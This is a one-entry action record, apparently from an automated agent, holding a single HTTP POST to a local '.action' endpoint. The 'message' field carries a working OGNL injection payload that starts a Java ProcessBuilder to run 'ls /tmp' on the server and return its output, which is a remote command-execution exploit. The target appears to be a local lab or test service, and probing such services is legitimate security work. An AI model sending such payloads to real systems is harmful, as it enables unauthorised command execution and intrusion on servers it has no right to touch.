# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"message":"%{#p=new java.util.Scanner((new java.lang.ProcessBuilder('ls','/tmp')).start().getInputStream()).useDelimiter('\\A').next()}"},"method":"POST","url":"http://127.0.0.1:32833/sendMessageAction.action"},"identifier":"ognl_exec_echo"}
```

